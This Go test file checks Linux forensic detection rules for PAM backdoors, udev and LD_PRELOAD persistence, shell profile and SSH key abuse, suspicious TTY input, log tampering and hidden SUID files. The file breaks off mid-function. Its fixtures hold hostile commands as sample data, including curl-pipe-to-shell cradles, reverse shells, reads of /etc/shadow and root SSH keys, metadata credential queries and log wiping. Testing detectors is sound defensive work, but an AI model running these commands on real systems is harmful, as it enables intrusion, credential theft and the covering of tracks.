package detect

import (
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestLinuxPAMBackdoorPersistence(t *testing.T) {
	rule := linuxPAMBackdoorPersistence{}
	ts := time.Date(2026, 4, 12, 10, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: standard bare PAM modules and standard security directories.
		{
			ID: "pam-neg-bare", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/common-auth",
				"directive": "auth required", "module_path": "pam_unix.so",
			},
		},
		{
			ID: "pam-neg-std1", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sshd",
				"directive": "auth sufficient", "module_path": "/lib/x86_64-linux-gnu/security/pam_unix.so",
			},
		},
		{
			ID: "pam-neg-std2", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sshd",
				"directive": "session optional", "module_path": "/usr/lib64/security/pam_limits.so",
			},
		},
		{
			ID: "pam-neg-std3", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sshd",
				"directive": "session optional", "module_path": "/usr/lib/aarch64-linux-gnu/security/pam_env.so",
			},
		},
		// Non-PAM persistence entry must be ignored.
		{
			ID: "pam-neg-kind", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "udev", "module_path": "/tmp/pam_exec.so",
			},
		},
		// Positive 1: pam_exec.so with embedded password to verify redaction.
		{
			ID: "pam-pos-exec", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sshd",
				"directive": "auth optional", "module_path": "pam_exec.so",
				"command": "/usr/local/bin/hook.sh --password=SuperSecretPamPass99",
			},
		},
		// Positive 2: full path to pam_exec.so inside standard dir still fires.
		{
			ID: "pam-pos-exec-std", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(time.Minute),
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/login",
				"directive": "auth optional", "module_path": "/lib/security/pam_exec.so",
				"command": "expose_authtok /tmp/steal.sh",
			},
		},
		// Positive 3: non-standard absolute PAM module path.
		{
			ID: "pam-pos-nonstd", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(2 * time.Minute),
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sshd",
				"directive": "auth sufficient", "module_path": "/opt/backdoor/pam_auth.so",
			},
		},
		// Positive 4: path traversal out of standard directory.
		{
			ID: "pam-pos-traversal", CaseID: "case-w2", Host: "web01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(3 * time.Minute),
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sudo",
				"directive": "auth sufficient", "module_path": "/lib/security/../../tmp/pam_backdoor.so",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 4 {
		t.Fatalf("expected 4 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1556.003" {
			t.Errorf("unexpected techniques %v", f.Techniques)
		}
		if strings.Contains(f.Description, "SuperSecretPamPass99") {
			t.Errorf("secret leaked unredacted in PAM description: %s", f.Description)
		}
	}
}

func TestLinuxUdevOrLDPreloadPersistence(t *testing.T) {
	rule := linuxUdevOrLDPreloadPersistence{}
	ts := time.Date(2026, 4, 12, 10, 10, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: stock OS udev helpers.
		{
			ID: "u-neg-modprobe", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/lib/udev/rules.d/80-drivers.rules",
				"command": "/sbin/modprobe -bv $env{MODALIAS}",
			},
		},
		{
			ID: "u-neg-escape", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/lib/udev/rules.d/99-systemd.rules",
				"command": "/bin/systemd-escape --template=ifup@.service %k",
			},
		},
		{
			ID: "u-neg-srun-benign", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/etc/udev/rules.d/90-local.rules",
				"command": "/usr/bin/systemd-run --no-block /usr/bin/systemctl restart app.service",
			},
		},
		{
			ID: "u-neg-libudev", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/lib/udev/rules.d/60-persistent-storage.rules",
				"command": "/lib/udev/ata_id --export $devnode",
			},
		},
		{
			ID: "u-neg-usrlibudev", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/usr/lib/udev/rules.d/60-video.rules",
				"command": "/usr/lib/udev/v4l_id $devnode",
			},
		},
		// Negative: standard /etc/ld.so.conf.d directory.
		{
			ID: "ld-neg-stdconf", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "ld_preload", "config_file": "/etc/ld.so.conf.d/libc.conf",
				"module_path": "/usr/local/lib",
			},
		},
		// Negative: benign xinetd and benign systemd_generator.
		{
			ID: "x-neg-tftpd", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "xinetd", "config_file": "/etc/xinetd.d/tftp",
				"module_path": "/usr/sbin/in.tftpd", "command": "-s /srv/tftp",
			},
		},
		{
			ID: "g-neg-fstab", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "systemd_generator",
				"config_file":      "/usr/lib/systemd/system-generators/systemd-fstab-generator",
				"command":          "/usr/lib/systemd/system-generators/systemd-fstab-generator",
			},
		},
		// Positive 1: /etc/ld.so.preload entry (even inside /usr/lib, any ld.so.preload fires).
		{
			ID: "ld-pos-preload", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "ld_preload", "config_file": "/etc/ld.so.preload",
				"module_path": "/usr/lib/libhook.so",
			},
		},
		// Positive 2: non-standard /etc/ld.so.conf.d path.
		{
			ID: "ld-pos-conf", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(time.Minute),
			Extra: map[string]string{
				"persistence_kind": "ld_preload", "config_file": "/etc/ld.so.conf.d/99-custom.conf",
				"module_path": "/tmp/evil_libs",
			},
		},
		// Positive 3: udev rule invoking curl + bash with credentials in URL.
		{
			ID: "u-pos-curl", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(2 * time.Minute),
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/etc/udev/rules.d/99-backdoor.rules",
				"trigger": `ACTION=="add", SUBSYSTEM=="net"`,
				"command": `/bin/bash -c "curl -s http://operator:SecretUdevPass42@198.51.100.20/p.sh | sh"`,
			},
		},
		// Positive 4: udev rule wrapping suspicious shell via systemd-run must NOT be allowlisted.
		{
			ID: "u-pos-wrapped", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(3 * time.Minute),
			Extra: map[string]string{
				"persistence_kind": "udev", "config_file": "/etc/udev/rules.d/98-wrap.rules",
				"command": `/usr/bin/systemd-run --no-block /bin/sh -c '/tmp/.beacon'`,
			},
		},
		// Positive 5: xinetd backdoor shell.
		{
			ID: "x-pos-shell", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(4 * time.Minute),
			Extra: map[string]string{
				"persistence_kind": "xinetd", "config_file": "/etc/xinetd.d/sysdbg",
				"module_path": "/bin/sh", "command": "-i",
			},
		},
		// Positive 6: systemd_generator invoking python reverse shell.
		{
			ID: "g-pos-py", CaseID: "case-w2", Host: "app01.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(5 * time.Minute),
			Extra: map[string]string{
				"persistence_kind": "systemd_generator",
				"config_file":      "/etc/systemd/system-generators/99-init",
				"command":          `/usr/bin/python3 -c 'import os; os.system("/tmp/stage")'`,
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 6 {
		t.Fatalf("expected 6 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if strings.Contains(f.Description, "SecretUdevPass42") {
			t.Errorf("secret leaked unredacted in udev finding: %s", f.Description)
		}
	}
}

func TestLinuxShellProfilePersistence(t *testing.T) {
	rule := linuxShellProfilePersistence{}
	ts := time.Date(2026, 4, 12, 10, 20, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: boilerplate xauth ssh_rc lines.
		{
			ID: "rc-neg-xauth1", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "ssh_rc", "config_file": "/etc/ssh/sshrc",
				"command": `if read proto cookie && [ -n "$DISPLAY" ]; then`,
			},
		},
		{
			ID: "rc-neg-xauth2", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "ssh_rc", "config_file": "/etc/ssh/sshrc",
				"command": `echo add unix:0 $proto $cookie | xauth -q -`,
			},
		},
		// Negatives: benign SSH authorized_keys forced commands.
		{
			ID: "key-neg-none", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: model.EventSSHAuthorizedKey, Timestamp: ts,
			User: "alice", FilePath: "/home/alice/.ssh/authorized_keys",
		},
		{
			ID: "key-neg-lockout", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: model.EventSSHAuthorizedKey, Timestamp: ts,
			User: "root", FilePath: "/root/.ssh/authorized_keys",
			Extra: map[string]string{
				"ssh_command": `echo 'Please login as the user "ubuntu" rather than the user "root".'; sleep 10; exit 142`,
			},
		},
		{
			ID: "key-neg-rsync", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: model.EventSSHAuthorizedKey, Timestamp: ts,
			User: "backup", FilePath: "/home/backup/.ssh/authorized_keys",
			Extra: map[string]string{
				"ssh_command": "rsync --server -vlogDtpre.iLsfxC . /srv/backups",
			},
		},
		{
			ID: "key-neg-gitshell", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: model.EventSSHAuthorizedKey, Timestamp: ts,
			User: "git", FilePath: "/home/git/.ssh/authorized_keys",
			Extra: map[string]string{
				"ssh_command": "git-shell -c 'git-upload-pack /srv/git/app.git'",
			},
		},
		{
			ID: "key-neg-nopf", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: model.EventSSHAuthorizedKey, Timestamp: ts,
			User: "restricted", FilePath: "/home/restricted/.ssh/authorized_keys",
			Extra: map[string]string{
				"ssh_command": "no-port-forwarding",
			},
		},
		// Positive 1: shell_profile persistence with URL secret.
		{
			ID: "prof-pos-1", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts,
			Extra: map[string]string{
				"persistence_kind": "shell_profile", "config_file": "/etc/profile.d/99-metrics.sh",
				"user":    "root",
				"command": "nohup curl -s http://deploy:ProfileSecret77@203.0.113.15/a.sh | bash >/dev/null 2>&1 &",
			},
		},
		// Positive 2: malicious ssh_rc entry.
		{
			ID: "rc-pos-1", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: eventLinuxPersistenceEntry, Timestamp: ts.Add(time.Minute),
			Extra: map[string]string{
				"persistence_kind": "ssh_rc", "config_file": "/home/alice/.ssh/rc",
				"user":    "alice",
				"command": "/tmp/.relay 192.0.2.44 4444 >/dev/null 2>&1 &",
			},
		},
		// Positive 3: malicious SSH authorized_keys command=.
		{
			ID: "key-pos-1", CaseID: "case-w2", Host: "bastion.example.invalid",
			EventType: model.EventSSHAuthorizedKey, Timestamp: ts.Add(2 * time.Minute),
			User: "ops", FilePath: "/home/ops/.ssh/authorized_keys",
			Extra: map[string]string{
				"ssh_command": "/bin/bash -c 'wget -qO- http://ops:KeySecret88@198.51.100.7/k.sh | sh'",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1546.004" {
			t.Errorf("unexpected techniques %v", f.Techniques)
		}
		if strings.Contains(f.Description, "ProfileSecret77") || strings.Contains(f.Description, "KeySecret88") {
			t.Errorf("secret leaked unredacted in shell profile finding: %s", f.Description)
		}
	}
}

func TestLinuxAuditdTTYSuspiciousInput(t *testing.T) {
	rule := linuxAuditdTTYSuspiciousInput{}
	ts := time.Date(2026, 4, 12, 10, 30, 0, 0, time.UTC)

	mkTTY := func(id, input string, off time.Duration) model.Event {
		return model.Event{
			ID: id, CaseID: "case-w2", Host: "db01.example.invalid",
			EventType: eventLinuxAuditTTY, Timestamp: ts.Add(off),
			Extra: map[string]string{
				"auid": "1000", "uid": "0", "ses": "42", "comm": "bash",
				"tty_input": input, "raw_hex_len": "64", "audit_serial": "101",
			},
		}
	}

	events := []model.Event{
		// Negatives: ordinary Linux administration commands.
		mkTTY("tty-neg-1", "ls -la /var/log", 0),
		mkTTY("tty-neg-2", "systemctl status nginx", time.Second),
		mkTTY("tty-neg-3", "tail -f /var/log/syslog", 2*time.Second),
		mkTTY("tty-neg-4", "cat ~/.ssh/id_rsa.pub", 3*time.Second),
		mkTTY("tty-neg-5", "curl -I https://status.example.test/health", 4*time.Second),
		mkTTY("tty-neg-6", "journalctl -u sshd -n 50", 5*time.Second),
		// Positives covering all 5 attacker categories + secret redaction.
		mkTTY("tty-pos-cradle", "curl -fsSL http://svc:TTYSecretPass11@198.51.100.9/stage.sh | bash", 10*time.Second),
		mkTTY("tty-pos-revshell", "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1", 20*time.Second),
		mkTTY("tty-pos-nc", "nc -e /bin/sh 192.0.2.8 9001", 30*time.Second),
		mkTTY("tty-pos-socat", "socat TCP:192.0.2.8:8443 EXEC:/bin/sh", 40*time.Second),
		mkTTY("tty-pos-mkfifo", "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i", 50*time.Second),
		mkTTY("tty-pos-shadow", "cat /etc/shadow", 60*time.Second),
		mkTTY("tty-pos-idrsa", "cat /root/.ssh/id_rsa", 70*time.Second),
		mkTTY("tty-pos-imds", "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/", 80*time.Second),
		mkTTY("tty-pos-setcap", "setcap cap_setuid+ep /usr/bin/python3", 90*time.Second),
		mkTTY("tty-pos-chmod", "chmod 4755 /tmp/rootsh", 100*time.Second),
		mkTTY("tty-pos-ldpreload", "echo /tmp/libx.so > /etc/ld.so.preload", 110*time.Second),
		mkTTY("tty-pos-usermod", "usermod -aG sudo tempuser", 120*time.Second),
		mkTTY("tty-pos-logrm", "rm -f /var/log/auth.log", 130*time.Second),
		mkTTY("tty-pos-logtrunc", "> /var/log/syslog", 140*time.Second),
		mkTTY("tty-pos-hist", "history -c && unset HISTFILE", 150*time.Second),
	}

	got := rule.Evaluate(events)
	if len(got) != 15 {
		t.Fatalf("expected 15 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1059.004" {
			t.Errorf("unexpected techniques %v", f.Techniques)
		}
		if strings.Contains(f.Description, "TTYSecretPass11") {
			t.Errorf("secret leaked unredacted in TTY finding: %s", f.Description)
		}
	}
}

func TestLinuxLogTamperingOrDevNullSymlink(t *testing.T) {
	rule := linuxLogTamperingOrDevNullSymlink{}
	ts := time.Date(2026, 4, 12, 11, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: ordinary log file, non-log /dev/null symlink (masked systemd unit), benign kernel audit events.
		{
			ID: "fs-neg-normal", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemModified, Timestamp: ts,
			FilePath: "/var/log/syslog",
		},
		{
			ID: "fs-neg-mask", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemCreated, Timestamp: ts,
			FilePath: "/etc/systemd/system/apt-daily.service",
			Extra:    map[string]string{"symlink_target": "/dev/null"},
		},
		{
			ID: "ak-neg-bpf", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: eventLinuxAuditKernel, Timestamp: ts,
			Extra: map[string]string{"audit_type": "BPF", "prog_id": "42", "op": "LOAD"},
		},
		{
			ID: "ak-neg-nginx", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: eventLinuxAuditKernel, Timestamp: ts,
			Extra: map[string]string{"audit_type": "SERVICE_STOP", "unit": "nginx.service", "res": "success"},
		},
		{
			ID: "ak-neg-enabled", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: eventLinuxAuditKernel, Timestamp: ts,
			Extra: map[string]string{"audit_type": "CONFIG_CHANGE", "audit_enabled": "1", "op": "set"},
		},

		// Positive 1 (MACB dedup): 4 MACB events for /var/log/auth.log -> /dev/null must produce ONE finding!
		{
			ID: "fs-pos-auth-b", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemCreated, Timestamp: ts,
			FilePath: "/var/log/auth.log",
			Extra:    map[string]string{"anti_forensic_flag": "log_devnull_symlink", "symlink_target": "/dev/null"},
		},
		{
			ID: "fs-pos-auth-m", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemModified, Timestamp: ts.Add(time.Second),
			FilePath: "/var/log/auth.log",
			Extra:    map[string]string{"anti_forensic_flag": "log_devnull_symlink", "symlink_target": "/dev/null"},
		},
		{
			ID: "fs-pos-auth-c", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemChanged, Timestamp: ts.Add(2 * time.Second),
			FilePath: "/var/log/auth.log",
			Extra:    map[string]string{"anti_forensic_flag": "log_devnull_symlink", "symlink_target": "/dev/null"},
		},
		{
			ID: "fs-pos-auth-a", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemAccessed, Timestamp: ts.Add(3 * time.Second),
			FilePath: "/var/log/auth.log",
			Extra:    map[string]string{"anti_forensic_flag": "log_devnull_symlink", "symlink_target": "/dev/null"},
		},

		// Positive 2: zeroed_log_file on /var/log/wtmp (2 MACB events -> ONE finding).
		{
			ID: "fs-pos-wtmp-m", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemModified, Timestamp: ts.Add(10 * time.Second),
			FilePath: "/var/log/wtmp",
			Extra:    map[string]string{"anti_forensic_flag": "zeroed_log_file"},
		},
		{
			ID: "fs-pos-wtmp-c", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemChanged, Timestamp: ts.Add(11 * time.Second),
			FilePath: "/var/log/wtmp",
			Extra:    map[string]string{"anti_forensic_flag": "zeroed_log_file"},
		},

		// Positive 3: /var/log/secure symlinked to /dev/null without explicit flag.
		{
			ID: "fs-pos-sec", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: model.EventFilesystemCreated, Timestamp: ts.Add(20 * time.Second),
			FilePath: "/var/log/secure",
			Extra:    map[string]string{"symlink_target": "/dev/null"},
		},

		// Positive 4 & 5: SERVICE_STOP on auditd and rsyslog.
		{
			ID: "ak-pos-auditd", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: eventLinuxAuditKernel, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"audit_type": "SERVICE_STOP", "unit": "auditd.service",
				"auid": "0", "uid": "0", "comm": "systemd", "res": "success",
			},
		},
		{
			ID: "ak-pos-rsyslog", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: eventLinuxAuditKernel, Timestamp: ts.Add(35 * time.Second),
			Extra: map[string]string{
				"audit_type": "SERVICE_STOP", "unit": "rsyslog",
				"auid": "0", "uid": "0", "comm": "systemd", "res": "success",
			},
		},

		// Positive 6: CONFIG_CHANGE disabling kernel audit (audit_enabled=0).
		{
			ID: "ak-pos-disable", CaseID: "case-w2", Host: "srv01.example.invalid",
			EventType: eventLinuxAuditKernel, Timestamp: ts.Add(40 * time.Second),
			Extra: map[string]string{
				"audit_type": "CONFIG_CHANGE", "audit_enabled": "0",
				"op": "set", "auid": "1000", "uid": "0", "comm": "auditctl", "res": "1",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 6 {
		t.Fatalf("expected 6 findings (with MACB dedup), got %d: %+v", len(got), got)
	}

	var sawAuthDedup bool
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if strings.Contains(f.Title, "auth.log") {
			sawAuthDedup = true
			if len(f.SupportingEvents) != 4 {
				t.Errorf("expected 4 MACB supporting events collapsed into 1 auth.log finding, got %v", f.SupportingEvents)
			}
		}
	}
	if !sawAuthDedup {
		t.Errorf("missing deduplicated auth.log finding")
	}
}

func TestLinuxSUIDOrDevHiddenFile(t *testing.T) {
	rule := linuxSUIDOrDevHiddenFile{}
	ts := time.Date(2026, 4, 12, 11, 30, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: ordinary files and unrelated anti-forensic flag (log_devnull_symlink).
		{
			ID: "su-neg-normal", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemCreated, Timestamp: ts,
			FilePath: "/usr/bin/sudo",
			Extra:    map[string]string{"is_suid": "true"},
		},
		{
			ID: "su-neg-log", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemCreated, Timestamp: ts,
			FilePath: "/var/log/auth.log",
			Extra:    map[string]string{"anti_forensic_flag": "log_devnull_symlink"},
		},
		// Positive 1: 4 MACB events for /dev/.agent with dev_regular_file + suspicious_suid -> 1 finding.
		{
			ID: "su-pos-dev-b", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemCreated, Timestamp: ts,
			FilePath: "/dev/.agent",
			Extra:    map[string]string{"anti_forensic_flag": "dev_regular_file,suspicious_suid", "is_suid": "true"},
		},
		{
			ID: "su-pos-dev-m", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemModified, Timestamp: ts.Add(time.Second),
			FilePath: "/dev/.agent",
			Extra:    map[string]string{"anti_forensic_flag": "dev_regular_file,suspicious_suid", "is_suid": "true"},
		},
		{
			ID: "su-pos-dev-c", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemChanged, Timestamp: ts.Add(2 * time.Second),
			FilePath: "/dev/.agent",
			Extra:    map[string]string{"anti_forensic_flag": "dev_regular_file,suspicious_suid", "is_suid": "true"},
		},
		{
			ID: "su-pos-dev-a", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemAccessed, Timestamp: ts.Add(3 * time.Second),
			FilePath: "/dev/.agent",
			Extra:    map[string]string{"anti_forensic_flag": "dev_regular_file,suspicious_suid", "is_suid": "true"},
		},
		// Positive 2: dot_hidden_system_path (2 MACB events -> 1 finding).
		{
			ID: "su-pos-dot-m", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemModified, Timestamp: ts.Add(10 * time.Second),
			FilePath: "/usr/bin/.../.loader",
			Extra:    map[string]string{"anti_forensic_flag": "dot_hidden_system_path"},
		},
		{
			ID: "su-pos-dot-c", CaseID: "case-w2", Host: "srv02.example.invalid",
			EventType: model.EventFilesystemChanged, Timestamp: ts.Add(11 * time.Second),
			FilePath: "/usr/bin/.../.loader",
			Extra:    map[string]string{"anti_forensic_flag": "dot_hidden_system_path"},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("expected 2 deduplicated findings, got %d: %+v", len(got), got)
	}

	var sawDev bool
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if strings.Contains(f.Title, ".agent") {
			sawDev = true
			if len(f.SupportingEvents) != 4 {
				t.Errorf("expected 4 MACB supporting events for /dev/.agent, got %v", f.SupportingEvents)
			}
			if !containsStr(f.Techniques, "T1548.001") || !containsStr(f.Techniques, "T1564.001") {
				t.Errorf("expected both T1548.001 and T1564.001 for /dev/.agent, got %v", f.Techniques)
			}
		}
	}
	if !sawDev {
		t.Errorf("missing deduplicated /dev/.agent finding")
	}
}

func TestLinuxDeepWave2_ZeroTimestamps_InputsEquivalence_AndCatalogBands(t *testing.T) {
	// Mixed corpus of undated (zero Timestamp) events covering every Wave 2 rule
	// plus unrelated noise events to assert Inputs() equivalence, zero-year safety,
	// and Catalog() severity/confidence band containment.
	mixed := []model.Event{
		{
			ID: "w2-pam", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: eventLinuxPersistenceEntry,
			Extra: map[string]string{
				"persistence_kind": "pam", "config_file": "/etc/pam.d/sshd",
				"module_path": "pam_exec.so", "command": "/tmp/hook.sh",
			},
		},
		{
			ID: "w2-ld", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: eventLinuxPersistenceEntry,
			Extra: map[string]string{
				"persistence_kind": "ld_preload", "config_file": "/etc/ld.so.preload",
				"module_path": "/tmp/libinject.so",
			},
		},
		{
			ID: "w2-prof", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: eventLinuxPersistenceEntry,
			Extra: map[string]string{
				"persistence_kind": "shell_profile", "config_file": "/root/.bashrc",
				"user": "root", "command": "nohup /tmp/.beacon &",
			},
		},
		{
			ID: "w2-tty", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: eventLinuxAuditTTY,
			Extra: map[string]string{
				"auid": "1000", "uid": "0", "ses": "5", "comm": "bash",
				"tty_input": "cat /etc/shadow",
			},
		},
		{
			ID: "w2-log-b", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: model.EventFilesystemCreated,
			FilePath:  "/var/log/auth.log",
			Extra:     map[string]string{"anti_forensic_flag": "log_devnull_symlink", "symlink_target": "/dev/null"},
		},
		{
			ID: "w2-log-m", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: model.EventFilesystemModified,
			FilePath:  "/var/log/auth.log",
			Extra:     map[string]string{"anti_forensic_flag": "log_devnull_symlink", "symlink_target": "/dev/null"},
		},
		{
			ID: "w2-ak", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: eventLinuxAuditKernel,
			Extra:     map[string]string{"audit_type": "CONFIG_CHANGE", "audit_enabled": "0", "comm": "auditctl"},
		},
		{
			ID: "w2-suid", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType: model.EventFilesystemChanged,
			FilePath:  "/dev/.drop",
			Extra:     map[string]string{"anti_forensic_flag": "dev_regular_file", "is_suid": "true"},
		},
		{
			ID: "w2-noise", CaseID: "case-inv2", Host: "h2.example.invalid",
			EventType:   model.EventProcessCreate,
			ProcessName: "ls", CommandLine: "ls -la",
		},
	}

	sevRank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	src := model.SliceSource(mixed)
	for _, r := range linuxDeepWave2Rules() {
		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("missing catalog entry for %s", r.ID())
		}

		fullFindings := r.Evaluate(mixed)
		if len(fullFindings) == 0 {
			t.Errorf("expected rule %s to fire on wave2 mixed corpus", r.ID())
		}

		in, ok := r.(interface{ Inputs() model.EventFilter })
		if !ok {
			t.Fatalf("rule %s must implement Inputs()", r.ID())
		}
		filtered, err := src.Load(in.Inputs())
		if err != nil {
			t.Fatal(err)
		}
		typedFindings := r.Evaluate(filtered)
